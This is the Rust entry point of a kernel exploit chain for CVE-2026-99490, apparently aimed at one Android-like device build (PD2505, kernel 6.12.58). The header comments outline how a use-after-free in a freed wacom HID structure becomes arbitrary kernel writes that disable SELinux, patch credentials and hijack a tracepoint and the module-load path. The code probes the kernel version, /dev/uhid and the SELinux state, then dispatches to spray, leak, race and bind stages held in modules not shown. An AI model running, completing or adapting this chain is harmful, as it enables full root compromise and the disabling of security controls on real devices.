//! PD2505 / 6.12.58 (gdf8d34) independent chain framework for CVE-2026-99490.
//!
//! Mechanism reference (facts only, own implementation): pad report parses a
//! freed sibling `struct wacom` tree and turns the UAF into up to three fixed
//! 8-byte stores; race A clears `selinux_state`, patches creds and the
//! `__tracepoint_sys_exit` callback list; race B closes the module-load fence
//! and calls finit_module.  See `docs/pd2505/CHAIN.md`.
//!
//! Stages: check | slide | leak | racea | bind | raceb | verify | run

#![allow(dead_code)]

mod fake;
mod finit;
mod hid;
mod pair;
mod kwrite;
mod profile;
mod race;
mod trace;
mod uhid;

use profile as P;
use std::process::exit;

#[repr(C)]
struct Utsname {
    sysname: [u8; 65],
    nodename: [u8; 65],
    release: [u8; 65],
    version: [u8; 65],
    machine: [u8; 65],
    domainname: [u8; 65],
}

extern "C" {
    fn uname(buf: *mut Utsname) -> i32;
}

fn uname_release() -> String {
    let mut u = Utsname {
        sysname: [0; 65],
        nodename: [0; 65],
        release: [0; 65],
        version: [0; 65],
        machine: [0; 65],
        domainname: [0; 65],
    };
    if unsafe { uname(&mut u) } != 0 {
        return String::new();
    }
    let end = u.release.iter().position(|&b| b == 0).unwrap_or(65);
    String::from_utf8_lossy(&u.release[..end]).into_owned()
}

fn check() -> bool {
    let rel = uname_release();
    if rel != P::RELEASE {
        eprintln!("[-] release mismatch: running={rel} profile={}", P::RELEASE);
        return false;
    }
    match std::fs::OpenOptions::new()
        .read(true)
        .write(true)
        .open("/dev/uhid")
    {
        Ok(_) => println!("[+] /dev/uhid ok"),
        Err(e) => {
            eprintln!("[-] /dev/uhid: {e}");
            return false;
        }
    }
    let enforce = std::fs::read_to_string("/sys/fs/selinux/enforce").unwrap_or_default();
    println!("[i] enforcing={} release={rel}", enforce.trim());
    true
}

fn main() {
    let stage = std::env::args().nth(1).unwrap_or_else(|| "run".into());
    println!("[i] pd2505-99490 framework; stage={stage}");

    let ok = match stage.as_str() {
        "check" => check(),
        "pair" => check() && pair::stage_pair(),
        "work" => check() && race::stage_work(),
        "udpspray" => race::stage_spray("udp", std::env::args().nth(2).and_then(|v| v.parse().ok()).unwrap_or(2000)),
        "msgspray" => race::stage_spray("msg", std::env::args().nth(2).and_then(|v| v.parse().ok()).unwrap_or(2000)),
        "workrace" => check() && race::stage_workrace(),
        "slide" => check() && trace::stage_slide(),
        "leak" => check() && race::stage_leak(),
        "racea" => check() && race::stage_race_a(),
        "bind" => finit::stage_bind(),
        "raceb" => check() && race::stage_race_b(),
        "verify" => finit::stage_verify(),
        "run" | "chain" => check() && race::stage_chain(),
        other => {
            eprintln!("usage: p3pd2505 <check|pair|work|workrace|udpspray|msgspray|slide|leak|racea|bind|raceb|verify|run>");
            eprintln!("unknown stage: {other}");
            false
        }
    };
    exit(if ok { 0 } else { 1 });
}
